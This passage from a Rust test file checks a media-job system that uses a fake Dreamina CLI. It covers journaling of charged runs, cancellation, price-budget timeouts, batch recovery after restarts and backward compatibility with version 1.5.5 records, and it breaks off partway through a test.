/// A charged run is never dropped from the journal by a cancel or by a recovery that could not reach it, which keeps
/// asking, and the space cannot be switched while a run is under way or a charged one is still journaled.
#[tokio::test]
async fn a_charged_run_stays_journaled_after_a_cancel_or_a_failed_recovery_and_holds_the_space() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    inner.newer.store(true, Ordering::SeqCst);
    let waiting = Arc::new(tokio::sync::Notify::new());
    let dreamina = stationary(Arc::new(HeldOrLostWait { inner: inner.clone(), waiting: waiting.clone(), lose: false }), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina.clone()), Some(4));
    let started = jobs
        .start(&json!({ "lane": DREAMINA_LANE, "kind": "image", "model": "seedream_4.5", "prompt": "a held fox", "options": { "aspectRatio": "1:1", "resolution": "2K" } }))
        .await
        .unwrap();
    let job_id = started["id"].as_str().unwrap().to_owned();
    waiting.notified().await;
    let busy = dreamina.set(&json!({ "space": { "team": "123" } })).await.unwrap_err();
    assert!(busy.contains("under way"), "{busy}");

    jobs.cancel(&job_id).await;
    let settled = settle_job(&jobs, &job_id).await;
    assert_eq!(settled["errorCode"], MEDIA_ALREADY_SUBMITTED, "{settled}");
    let journal = dir.path().join("media");
    assert!(read_submissions(&journal).contains_key(&job_id), "a cancel stops the waiting, not the charged run's record");
    let held = dreamina.set(&json!({ "space": { "team": "123" } })).await.unwrap_err();
    assert!(held.contains("charged run"), "{held}");
    assert!(runs_of(&inner, &["space", "use"]).is_empty());

    let asked = Arc::new(tokio::sync::Notify::new());
    let lost = Arc::new(HeldOrLostWait { inner: FakeCli::new(6), waiting: asked.clone(), lose: true });
    let restarted = stationary(lost, dir.path(), io);
    let restarted_jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(restarted), Some(4));
    asked.notified().await;
    assert_eq!(restarted_jobs.get(&job_id).unwrap()["status"], "running", "a query that went unanswered is asked again later");
    restarted_jobs.cancel(&job_id).await;
    let stopped = settle_job(&restarted_jobs, &job_id).await;
    assert_eq!(stopped["errorCode"], MEDIA_ALREADY_SUBMITTED, "{stopped}");
    assert!(read_submissions(&journal).contains_key(&job_id), "a recovery that could not reach the run keeps it for the next start");
}

/// A video edit names no more pictures than a video run takes without a limit of its own: more are refused before
/// anything is uploaded.
#[tokio::test]
async fn a_video_edit_naming_more_pictures_than_a_video_run_takes_uploads_nothing() {
    let (_dir, cli, dreamina) = connected_newer(9).await;
    let mut pictures = Vec::new();
    for _ in 0..8 {
        pictures.push(finished_image().await);
    }
    let source = [clip("video", "video/mp4", None)];
    let refused = generate(&dreamina, ("video", EDIT_VIDEO_EDIT), json!({}), pictures, &source).await.unwrap_err();
    assert_eq!(refused.code.as_deref(), Some("MEDIA_TOO_MANY_REFERENCES"), "{}", refused.message);
    assert!(runs_of(&cli, &["resource", "upload"]).is_empty());
}

/// A CLI whose translation check never answers, and that takes `schema_delay` to say what it takes.
struct SilentInspect {
    inner: Arc<FakeCli>,
    schema_delay: Duration,
}

#[async_trait]
impl DreaminaCli for SilentInspect {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if args.starts_with(&["node".to_owned(), "translate".to_owned(), "video".to_owned(), "inspect".to_owned()]) {
            return std::future::pending().await;
        }
        if args == ["schema"] {
            tokio::time::sleep(self.schema_delay).await;
        }
        self.inner.run(args, timeout, cancel).await
    }
}

/// Reading a translation's languages keeps to the price budget, taking its video off the canvas when it is over;
/// a CLI that cannot translate says so before the video is uploaded.
#[tokio::test(start_paused = true)]
async fn translation_languages_keep_to_the_price_budget_and_an_older_cli_uploads_nothing() {
    let (_dir, cli, dreamina) = connected(7).await;
    let source = clip("video", "video/mp4", None);
    let refused = dreamina.translation_languages(&source).await.unwrap_err();
    assert_eq!(refused.code.as_deref(), Some("MEDIA_OPTION_UNSUPPORTED"), "{}", refused.message);
    assert!(runs_of(&cli, &["resource", "upload"]).is_empty());

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(7);
    inner.newer.store(true, Ordering::SeqCst);
    let slow =
        stationary(Arc::new(SilentInspect { inner: inner.clone(), schema_delay: Duration::ZERO }), dir.path(), mixdog_rt::testing::tokens().durability_io);
    slow.set(&json!({ "connected": true })).await.unwrap();
    slow.set_price_budget(Duration::from_millis(300));
    let late = tokio::time::timeout(Duration::from_secs(10), slow.translation_languages(&source)).await.expect("ends at the budget").unwrap_err();
    assert_eq!(late.code.as_deref(), Some(MEDIA_PRICE_TIMEOUT));
    let imported = imported_nodes(&inner);
    let mut deleted = inner.deleted.subscribe();
    tokio::time::timeout(Duration::from_secs(10), deleted.wait_for(|nodes| imported.iter().all(|node| nodes.contains(node))))
        .await
        .expect("the video saved for the question is taken off")
        .unwrap();
}

/// Reading what the CLI takes and asking the video are one translation quote: together they keep to one price budget.
#[tokio::test(start_paused = true)]
async fn a_translation_quote_keeps_to_one_price_budget_however_long_the_cli_takes_to_say_what_it_takes() {
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(7);
    inner.newer.store(true, Ordering::SeqCst);
    let budget = Duration::from_secs(20);
    let slow = stationary(Arc::new(SilentInspect { inner, schema_delay: budget / 2 }), dir.path(), mixdog_rt::testing::tokens().durability_io);
    slow.set(&json!({ "connected": true })).await.unwrap();
    slow.set_price_budget(budget);
    let asked = tokio::time::Instant::now();
    let late = slow.translation_languages(&clip("video", "video/mp4", None)).await.unwrap_err();
    assert_eq!(late.code.as_deref(), Some(MEDIA_PRICE_TIMEOUT));
    assert!(asked.elapsed() < budget + Duration::from_secs(1), "the quote took {:?} of a {budget:?} budget", asked.elapsed());
}

/// Takes as many videos as the batch reworks.
struct BatchGenerator(Arc<DreaminaTestGenerator>);

#[async_trait]
impl MediaGenerator for BatchGenerator {
    async fn resolve(&self, lane: &str, kind: &str, model: &str) -> Result<ResolvedMedia, MediaFailure> {
        let mut resolved = self.0.resolve(lane, kind, model).await?;
        resolved.controls["maxVideoReferences"] = json!(3);
        Ok(resolved)
    }

    async fn generate(&self, req: GenerationRequest) -> Result<GeneratedMedia, MediaFailure> {
        self.0.generate(req).await
    }

    async fn lanes(&self) -> Value {
        json!([])
    }
}

/// A batch job recovered after a restart reports every result of the job, the ones saved before beside the one it
/// collected, each once and in the order of their sources, without the note of a run still to collect.
#[tokio::test]
async fn a_recovered_batch_job_reports_every_result_of_the_job_in_source_order() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let (dir, cli, dreamina) = connected(8).await;
    cli.unknown.lock().unwrap().push("1".to_owned());
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), Arc::new(BatchGenerator(DreaminaTestGenerator::new(dreamina))), Some(4));
    let video = json!({ "base64": "Y2xpcCBieXRlcw==", "mime": "video/mp4" });
    let started = jobs
        .start(&json!({ "lane": DREAMINA_LANE, "kind": "video", "model": EDIT_INTERPOLATE, "prompt": "smoother", "options": { "fps": 60 },
            "mediaReferences": [video.clone(), video.clone(), video] }))
        .await
        .unwrap();
    let job_id = started["id"].as_str().unwrap().to_owned();
    let first = settle_job(&jobs, &job_id).await;
    assert_eq!(first["status"], "done", "{first}");
    let before: Vec<Value> = first["assetIds"].as_array().cloned().unwrap_or_default();
    assert_eq!(before.len(), 2, "{first}");

    let store = Arc::new(MediaStore::new(dir.path(), io));
    let restarted = stationary(FakeCli::new(8), dir.path(), io);
    let restarted_jobs = MediaJobs::new(store.clone(), Arc::new(BatchGenerator(DreaminaTestGenerator::new(restarted))), Some(4));
    let recovered = settle_job(&restarted_jobs, &job_id).await;
    assert_eq!(recovered["status"], "done", "{recovered}");
    let ids: Vec<Value> = recovered["assetIds"].as_array().cloned().unwrap_or_default();
    let saved = store.assets_of_job(&job_id).unwrap();
    let sources: Vec<Value> =
        ids.iter().map(|id| saved.iter().find(|asset| asset["id"] == *id).map_or(Value::Null, |asset| asset["sourceIndex"].clone())).collect();
    assert_eq!(sources, [json!(0), json!(1), json!(2)], "{recovered}");
    assert_eq!((ids[0].clone(), ids[2].clone()), (before[0].clone(), before[1].clone()), "the results saved before are the same ones");
    assert_eq!(recovered["assetId"], before[0]);
    assert!(recovered.get("warning").is_none(), "{recovered}");
}

/// 1.5.5's job record (its `jobs.rs` `PersistedJob`): a record without the fields it requires is passed over.
#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
#[allow(dead_code, reason = "the fields 1.5.5 requires, read only to decode as it does")]
struct V155Job {
    id: String,
    kind: String,
    lane: String,
    model: String,
    prompt: String,
    options: Value,
    #[serde(default)]
    expected_count: Option<usize>,
    started_at: i64,
}

/// 1.5.5's journaled run (its `dreamina.rs` `DreaminaSubmission`), the fields it requires.
#[derive(serde::Deserialize)]
#[serde(rename_all = "camelCase")]
#[allow(dead_code, reason = "the fields 1.5.5 requires, read only to decode as it does")]
struct V155Run {
    kind: String,
    submit_id: String,
    project_id: String,
}

#[derive(Debug, PartialEq)]
enum V155Start {
    /// Neither cleaned nor resumed: its records stay as they are.
    LeftAlone,
    /// Taken for saved, or for never charged: its record and journal entry are removed.
    Removed,
    /// Resumed as one run, followed by this submit id alone.
    Resumed(String),
}

/// What 1.5.5's start (`jobs.rs` `build`) does with job `job` given the jobs file and the journal as they are, with
/// `saved` results of the job in the gallery. Its later writes are by the ids of the records it read.
fn v1_5_5_start(jobs_file: &Value, journal: &Value, saved: usize, job: &str) -> V155Start {
    let records = jobs_file.as_object().into_iter().flatten().filter_map(|(_, value)| serde_json::from_value::<V155Job>(value.clone()).ok());
    let Some(record) = records.into_iter().find(|record| record.id == job) else { return V155Start::LeftAlone };
    let expected = record.expected_count.or_else(|| record.options["count"].as_u64().map(|n| n as usize)).unwrap_or(1).max(1);
    if saved >= expected {
        return V155Start::Removed;
    }
    match serde_json::from_value::<V155Run>(journal[job].clone()) {
        Ok(run) => V155Start::Resumed(run.submit_id),
        Err(_) => V155Start::Removed,
    }
}

/// Keeps the jobs file and the journal as they stood at each call that submits a charged run.
struct AtSubmission {
    inner: Arc<FakeCli>,
    media: PathBuf,
    taken: Mutex<Vec<(Value, Value)>>,
}

#[async_trait]
impl DreaminaCli for AtSubmission {
    async fn installed(&self) -> bool {
        true
    }
    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }
    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if args.iter().any(|arg| arg.starts_with("--submit-id=")) {
            let read = |path: PathBuf| super::store::read_state(&path, Value::is_object).unwrap().unwrap_or(Value::Null);
            let files = (read(self.media.join("jobs.json")), read(super::dreamina::submissions_path(&self.media)));
            self.taken.lock().unwrap().push(files);
        }
        self.inner.run(args, timeout, cancel).await
    }
}

/// 1.5.5 leaves a batch job alone at every stage, so after a downgrade and a return to 1.5.6 the result still open is
/// collected: its record cannot be read by 1.5.5 from before the batch is submitted, while 1.5.6 reads it.
#[tokio::test]
async fn a_batch_job_is_left_alone_by_1_5_5_and_collected_after_the_return() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let media = dir.path().join("media");
    let inner = FakeCli::new(8);
    inner.unknown.lock().unwrap().push("1".to_owned());
    let cli = Arc::new(AtSubmission { inner, media: media.clone(), taken: Mutex::default() });
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let store = Arc::new(MediaStore::new(dir.path(), io));
    let jobs = MediaJobs::new(store.clone(), Arc::new(BatchGenerator(DreaminaTestGenerator::new(dreamina))), Some(4));
    let video = json!({ "base64": "Y2xpcCBieXRlcw==", "mime": "video/mp4" });
    let started = jobs
        .start(&json!({ "lane": DREAMINA_LANE, "kind": "video", "model": EDIT_INTERPOLATE, "prompt": "smoother", "options": { "fps": 60 },
            "mediaReferences": [video.clone(), video.clone(), video] }))
        .await
        .unwrap();
    let job_id = started["id"].as_str().unwrap().to_owned();
    assert_eq!(settle_job(&jobs, &job_id).await["status"], "done");

    // Before any result: the batch is journaled and its runs are being submitted.
    let (jobs_file, journal) = cli.taken.lock().unwrap().first().cloned().expect("the batch was submitted");
    assert!(journal[&job_id]["items"].as_array().is_some_and(|items| items.len() == 3), "{journal}");
    assert_eq!(v1_5_5_start(&jobs_file, &journal, 0, &job_id), V155Start::LeftAlone, "{jobs_file}");

    // Some saved, one run still open.
    let read = |path: PathBuf| super::store::read_state(&path, Value::is_object).unwrap().unwrap_or(Value::Null);
    let (jobs_file, journal) = (read(media.join("jobs.json")), read(super::dreamina::submissions_path(&media)));
    assert_eq!(store.assets_of_job(&job_id).unwrap().len(), 2);
    for saved in [0, 2, 3] {
        assert_eq!(v1_5_5_start(&jobs_file, &journal, saved, &job_id), V155Start::LeftAlone, "{jobs_file}");
    }

    // Back on 1.5.6, the open run is collected and the job ends with every result.
    let reopened = stationary(FakeCli::new(8), dir.path(), io);
    let reopened_jobs = MediaJobs::new(store.clone(), Arc::new(BatchGenerator(DreaminaTestGenerator::new(reopened))), Some(4));
    let recovered = settle_job(&reopened_jobs, &job_id).await;
    assert_eq!(recovered["status"], "done", "{recovered}");
    assert_eq!(store.assets_of_job(&job_id).unwrap().len(), 3);

    // All saved: nothing is left for 1.5.5 to clean or resume.
    let (jobs_file, journal) = (read(media.join("jobs.json")), read(super::dreamina::submissions_path(&media)));
    assert!(jobs_file.get(&job_id).is_none() && journal.get(&job_id).is_none(), "{jobs_file} {journal}");
    assert_eq!(v1_5_5_start(&jobs_file, &journal, 3, &job_id), V155Start::LeftAlone);
}

/// A job that runs once keeps its record as 1.5.5 reads it.
#[tokio::test]
async fn a_single_run_job_keeps_the_record_1_5_5_reads() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let media = dir.path().join("media");
    let cli = Arc::new(AtSubmission { inner: FakeCli::new(8), media: media.clone(), taken: Mutex::default() });
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), Arc::new(BatchGenerator(DreaminaTestGenerator::new(dreamina))), Some(4));
    let video = json!({ "base64": "Y2xpcCBieXRlcw==", "mime": "video/mp4" });
    let started = jobs
        .start(&json!({ "lane": DREAMINA_LANE, "kind": "video", "model": EDIT_INTERPOLATE, "prompt": "smoother", "options": { "fps": 60 },
            "mediaReferences": [video] }))
        .await
        .unwrap();
    let job_id = started["id"].as_str().unwrap().to_owned();
    assert_eq!(settle_job(&jobs, &job_id).await["status"], "done");
    let (jobs_file, journal) = cli.taken.lock().unwrap().first().cloned().expect("the run was submitted");
    assert_eq!(jobs_file[&job_id]["id"], json!(job_id), "{jobs_file}");
    assert!(jobs_file[&job_id].get("batchJobId").is_none(), "{jobs_file}");
    assert!(matches!(v1_5_5_start(&jobs_file, &journal, 0, &job_id), V155Start::Resumed(_)));
}

/// Whether 1.5.5's recovery of a transparent picture submits a cutout for it (its `cut_out`: a picture with a cutout
/// recorded at its place follows that one, stopping every later one if it failed; else a new one is submitted). A
/// record it cannot read as its run counts as one it would not recover.
fn v1_5_5_submits_a_cutout(record: &Value, pictures: usize) -> bool {
    let readable = |entry: &Value, keys: &[&str]| keys.iter().all(|key| entry[*key].is_string());
    let cutouts = record["cutouts"].as_array().cloned().unwrap_or_default();
    assert!(readable(record, &["kind", "submitId", "projectId"]), "1.5.5 cannot read {record}");
    assert!(cutouts.iter().all(|cutout| cutout["index"].is_u64() && readable(cutout, &["submitId", "projectId"])), "1.5.5 cannot read {record}");
    if record["kind"] != "node" {
        return false;
    }
    let mut stopped = false;
    for index in 0..pictures {
        if let Some(cutout) = cutouts.iter().find(|cutout| cutout["index"] == index) {
            stopped |= cutout["failed"] == true;
            continue;
        }
        if !stopped {
            return true;
        }
    }
    false
}

/// A picture the model makes transparent itself is journaled so 1.5.5, recovering it after a downgrade, owes it no
/// cutout and submits none.
#[tokio::test]
async fn a_picture_made_transparent_is_journaled_as_owing_1_5_5_no_cutout() {
    struct Journaled(PathBuf, Arc<Mutex<Option<Value>>>);
    impl SubmissionHook for Journaled {
        fn try_mark_submitted(&self) -> bool {
            let journal = super::store::read_state(&self.0, Value::is_object).unwrap().unwrap();
            *self.1.lock().unwrap() = Some(journal["job-own-background"].clone());
            true
        }
        fn clear_submitted(&self) {}
    }
    let (dir, cli, dreamina) = connected_newer(6).await;
    let record = Arc::new(Mutex::new(None));
    let journal = super::dreamina::submissions_path(&dir.path().join("media"));
    let _guard = register_submitted_hook("job-own-background", Arc::new(Journaled(journal, record.clone())));
    let mut options = json!({ "aspectRatio": "1:1", "resolution": "2K", "count": 2, "background": "transparent" });
    options[JOB_ID_OPTION] = json!("job-own-background");
    generate(&dreamina, ("image", "seedream_5.5"), options, Vec::new(), &[]).await.unwrap();
    assert!(!cli.steps().iter().any(|step| step == "node cutout"));
    let record = record.lock().unwrap().clone().expect("the run was journaled before it was submitted");
    assert!(!v1_5_5_submits_a_cutout(&record, 2), "{record}");
}

/// A CLI too old for the account's team spaces is the update shown, even when another update is recommended.
#[tokio::test]
async fn an_update_required_for_team_spaces_wins_over_a_recommended_one() {
    let dir = tempfile::tempdir().unwrap();
    let cli = Arc::new(FakeCli::with(6, true, Some(json!({ "recommendedVersion": "1.5.3", "releaseSummary": "Fixes" }))));
    cli.newer.store(true, Ordering::SeqCst);
    *cli.discovery.lock().unwrap() = Some(json!({ "status": "known", "hasTeamSpace": true, "teams": [],
        "clientUpgrade": { "currentVersion": "1.5.2", "minimumSupportedVersion": "1.6.0", "upgradeUrl": "https://dreamina.example/cli" } }));
    let dreamina = stationary(cli, dir.path(), mixdog_rt::testing::tokens().durability_io);
    let status = dreamina.set(&json!({ "connected": true })).await.unwrap();
    assert_eq!((status["update"]["version"].clone(), status["update"]["required"].clone()), (json!("1.6.0"), json!(true)), "{status}");
}

/// A CLI whose runs stay unfinished whatever it is told: a query takes a second and answers that the run still runs, unless its run is in `done` (it has finished), in `absent` (Dreamina
/// holds no record of it) or in `resubmittable` (it holds none and says it could be submitted again), or the query
/// asks for a sign-in while `signed_out` is set, or fails at once while `unanswered` is. Downloads go through while
/// `downloads` is open. Every query is kept with its window, and the most under way at once.
struct Unfinished {
    inner: Arc<FakeCli>,
    done: Mutex<Vec<String>>,
    absent: Mutex<Vec<String>>,
    resubmittable: Mutex<Vec<String>>,
    signed_out: AtomicBool,
    unanswered: AtomicBool,
    /// Each query reports another progress.
    moving: AtomicBool,
    queries: Mutex<Vec<(String, String)>>,
    under_way: AtomicUsize,
    most_at_once: AtomicUsize,
    downloads: watch::Sender<bool>,
    /// What every download answers instead, while set.
    failing_fetch: Mutex<Option<CliReply>>,
}

impl Unfinished {
    fn new() -> Arc<Self> {
        Arc::new(Self {
            inner: FakeCli::new(6),
            done: Mutex::default(),
            absent: Mutex::default(),
            resubmittable: Mutex::default(),
            signed_out: AtomicBool::new(false),
            unanswered: AtomicBool::new(false),
            moving: AtomicBool::new(false),
            queries: Mutex::default(),
            under_way: AtomicUsize::new(0),
            most_at_once: AtomicUsize::new(0),
            downloads: watch::channel(true).0,
            failing_fetch: Mutex::default(),
        })
    }

    /// The window of every query of `submit`, in order.
    fn windows_of(&self, submit: &str) -> Vec<String> {
        self.queries.lock().unwrap().iter().filter(|(asked, _)| asked == submit).map(|(_, window)| window.clone()).collect()
    }
}

#[async_trait]
impl DreaminaCli for Unfinished {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) {
            let (submit, window) = (args[2].clone(), value_of(&args, "--timeout").to_owned());
            self.queries.lock().unwrap().push((submit.clone(), window.clone()));
            if self.done.lock().unwrap().contains(&submit) {
                return self.inner.run(args, timeout, cancel).await;
            }
            if self.absent.lock().unwrap().contains(&submit) {
                return ok(json!({ "state": "unknown", "resources": [], "submission": { "state": "absent", "resubmittable": false } }));
            }
            if self.resubmittable.lock().unwrap().contains(&submit) {
                return ok(json!({ "state": "unknown", "resources": [], "submission": { "state": "absent", "resubmittable": true } }));
            }
            if self.signed_out.load(Ordering::SeqCst) {
                return FakeCli::login_required();
            }
            if self.unanswered.load(Ordering::SeqCst) {
                return CliReply {
                    exit: 1,
                    timed_out: false,
                    body: json!({ "ok": false, "error": { "code": 1, "message": "The service did not answer." } }),
                    output: String::new(),
                };
            }
            let under_way = self.under_way.fetch_add(1, Ordering::SeqCst) + 1;
            self.most_at_once.fetch_max(under_way, Ordering::SeqCst);
            tokio::time::sleep(Duration::from_secs(1)).await;
            self.under_way.fetch_sub(1, Ordering::SeqCst);
            let mut data = json!({ "state": "running" });
            if self.moving.load(Ordering::SeqCst) {
                data["progress"] = json!(self.queries.lock().unwrap().len() % 90 + 5);
            }
            return CliReply { exit: 20, timed_out: false, body: json!({ "ok": false, "data": data }), output: String::new() };
        }
        if args.starts_with(&["resource".to_owned(), "download".to_owned()]) {
            let _ = self.downloads.subscribe().wait_for(|open| *open).await;
            if let Some(failed) = self.failing_fetch.lock().unwrap().clone() {
                return failed;
            }
        }
        self.inner.run(args, timeout, cancel).await
    }
}

/// The job once it has settled, followed on the runtime's clock however long that takes.
async fn ended(jobs: &MediaJobs, id: &str) -> Value {
    loop {
        let job = jobs.get(id).unwrap();
        if job["status"] != "running" && job["status"] != "queued" {
            return job;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
}

/// `count` charged runs a start `ago` before now left for the next one: each charged, then canceled while it was followed,
/// so only its records remain. Their jobs and submissions.
async fn left_charged(dir: &std::path::Path, ago: Duration, count: usize) -> Vec<(String, String)> {
    let io = mixdog_rt::testing::tokens().durability_io;
    let waiting = Arc::new(tokio::sync::Notify::new());
    let dreamina = stationary(Arc::new(HeldOrLostWait { inner: FakeCli::new(6), waiting: waiting.clone(), lose: false }), dir, io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let (wall, back) = (Marks::default().now, i64::try_from(ago.as_millis()).unwrap());
    let then = Marks { now: Arc::new(move || wall() - back), ..Marks::default() };
    let jobs = MediaJobs::new(Arc::new(MediaStore::with_marks(dir, io, then)), DreaminaTestGenerator::new(dreamina), Some(count));
    let mut runs = Vec::new();
    for _ in 0..count {
        let request = json!({ "lane": DREAMINA_LANE, "kind": "image", "model": "seedream_4.5", "prompt": "a paper boat", "options": { "aspectRatio": "1:1", "resolution": "2K" } });
        let id = jobs.start(&request).await.unwrap()["id"].as_str().unwrap().to_owned();
        waiting.notified().await;
        jobs.cancel(&id).await;
        assert_eq!(ended(&jobs, &id).await["errorCode"], MEDIA_ALREADY_SUBMITTED);
        let submit = read_submissions(&dir.join("media"))[&id].submit_id.clone();
        runs.push((id, submit));
    }
    runs
}

/// Before a charged run is given up at the time Dreamina keeps one, Dreamina is asked about it once: a result it has is
/// collected; a run still unfinished, or one it holds no record of (which its recovery guide counts as accepted unless
/// it says the run could be submitted again, and then leaves to the user), is said to be so with where it is, its
/// records kept for the next start. None is sent again.
#[tokio::test(start_paused = true)]
async fn a_charged_run_past_the_time_dreamina_keeps_it_is_asked_about_once_before_it_is_given_up() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let runs = left_charged(dir.path(), Duration::from_secs(8 * 24 * 3600), 4).await;
    let [(made, made_submit), (open, open_submit), (absent, absent_submit), (unknown, unknown_submit)] = <[_; 4]>::try_from(runs).unwrap();
    let cli = Unfinished::new();
    cli.done.lock().unwrap().push(made_submit.clone());
    cli.absent.lock().unwrap().push(absent_submit.clone());
    cli.resubmittable.lock().unwrap().push(unknown_submit.clone());
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(stationary(cli.clone(), dir.path(), io)), Some(4));
    let settled = |job: &Value| job["errorCode"] != MEDIA_TIMEOUT;
    let collected = once(&jobs, &made, settled).await;
    assert_eq!(collected["status"], "done", "{collected}");
    for id in [&open, &absent] {
        let unfinished = once(&jobs, id, settled).await;
        assert_eq!((unfinished["status"].as_str(), unfinished["errorCode"].as_str()), (Some("failed"), Some(MEDIA_ALREADY_SUBMITTED)), "{unfinished}");
        let said = unfinished["error"].as_str().unwrap();
        assert!(said.contains("7 days") && said.contains("project-1"), "it says why and where the result is: {unfinished}");
    }
    let left = once(&jobs, &unknown, settled).await;
    assert_eq!((left["status"].as_str(), left["errorCode"].as_str()), (Some("failed"), Some(MEDIA_ALREADY_SUBMITTED)), "{left}");
    let said = left["error"].as_str().unwrap();
    assert!(said.contains("could be submitted again") && said.contains("project-1"), "it says what Dreamina said and where to look: {left}");
    for submit in [&made_submit, &open_submit, &absent_submit, &unknown_submit] {
        assert_eq!(cli.windows_of(submit), ["0"], "each is asked about once");
    }
    assert!(runs_of(&cli.inner, &["node", "run"]).is_empty(), "nothing is sent again");
    let mut journaled: Vec<String> = read_submissions(&dir.path().join("media")).into_keys().collect();
    journaled.sort();
    let mut kept = vec![open.clone(), absent.clone(), unknown.clone()];
    kept.sort();
    assert_eq!(journaled, kept, "only the collected run gives up its record");
    let next = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(stationary(Unfinished::new(), dir.path(), io)), Some(4));
    assert!(next.get(&made).is_none(), "nothing of the collected run is left");
    for id in [&open, &absent, &unknown] {
        assert!(next.get(id).is_some(), "the next start asks about {id} again");
    }
}

/// A charged run Dreamina holds no record of when it is followed is not taken as gone (its recovery guide counts it as
/// accepted): it is asked about again at a low rate, keeps its records, and is collected once Dreamina has it.
#[tokio::test(start_paused = true)]
async fn a_charged_run_dreamina_holds_no_record_of_is_followed_on_and_collected_once_it_answers() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let runs = left_charged(dir.path(), Duration::from_secs(60), 1).await;
    let (job, submit) = runs[0].clone();
    let cli = Unfinished::new();
    cli.absent.lock().unwrap().push(submit.clone());
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(stationary(cli.clone(), dir.path(), io)), Some(4));
    tokio::time::sleep(Duration::from_secs(50 * 60)).await;
    assert_eq!(jobs.get(&job).unwrap()["status"], "running", "{}", jobs.get(&job).unwrap());
    let asked = cli.windows_of(&submit).len();
    // A query after pauses of 30 s doubling to ten minutes: about ten in the hour.
    assert!((2..=12).contains(&asked), "{asked} queries");
    assert!(read_submissions(&dir.path().join("media")).contains_key(&job), "its records stay while Dreamina has no record of it");
    cli.absent.lock().unwrap().clear();
    cli.done.lock().unwrap().push(submit.clone());
    let done = ended(&jobs, &job).await;
    assert_eq!(done["status"], "done", "{done}");
    assert!(runs_of(&cli.inner, &["node", "run"]).is_empty(), "nothing is sent again");
    assert!(!read_submissions(&dir.path().join("media")).contains_key(&job), "its records go once the result is saved");
}

/// A query of a charged run that goes unanswered does not end its collection: it is asked again on the low rate of a
/// run without its slot, and collected once Dreamina answers. The run is sent once.
#[tokio::test(start_paused = true)]
async fn a_charged_run_whose_query_goes_unanswered_is_asked_again_at_a_low_rate_and_collected() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = Unfinished::new();
    cli.unanswered.store(true, Ordering::SeqCst);
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(1));
    let request = json!({ "lane": DREAMINA_LANE, "kind": "image", "model": "seedream_4.5", "prompt": "a paper boat", "options": { "aspectRatio": "1:1", "resolution": "2K" } });
    let id = jobs.start(&request).await.unwrap()["id"].as_str().unwrap().to_owned();
    tokio::time::sleep(Duration::from_secs(50 * 60)).await;
    assert_eq!(jobs.get(&id).unwrap()["status"], "running", "{}", jobs.get(&id).unwrap());
    let submit = read_submissions(&dir.path().join("media"))[&id].submit_id.clone();
    let asked = cli.windows_of(&submit).len();
    // A query after pauses of 30 s doubling to ten minutes: about ten in the hour.
    assert!((2..=12).contains(&asked), "{asked} queries");
    cli.done.lock().unwrap().push(submit);
    let done = ended(&jobs, &id).await;
    assert_eq!(done["status"], "done", "{done}");
    assert_eq!(runs_of(&cli.inner, &["node", "run"]).len(), 1, "the run is sent once");
}

/// A charged run followed while Dreamina asks for a sign-in is still asked about, and its job says it waits for the
/// user to sign in to Dreamina and where; once signed in it is collected, and a job canceled meanwhile no longer says so.
#[tokio::test(start_paused = true)]
async fn a_charged_run_followed_while_dreamina_asks_for_a_sign_in_says_so_on_its_job_and_is_collected_after_it() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let runs = left_charged(dir.path(), Duration::from_secs(60), 2).await;
    let [(job, submit), (stopped, _)] = <[_; 2]>::try_from(runs).unwrap();
    let cli = Unfinished::new();
    cli.signed_out.store(true, Ordering::SeqCst);
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(stationary(cli.clone(), dir.path(), io)), Some(4));
    // Past the time its job has: waiting for the user is no timeout.
    tokio::time::sleep(Duration::from_secs(2 * 3600)).await;
    for id in [&job, &stopped] {
        let waiting = jobs.get(id).unwrap();
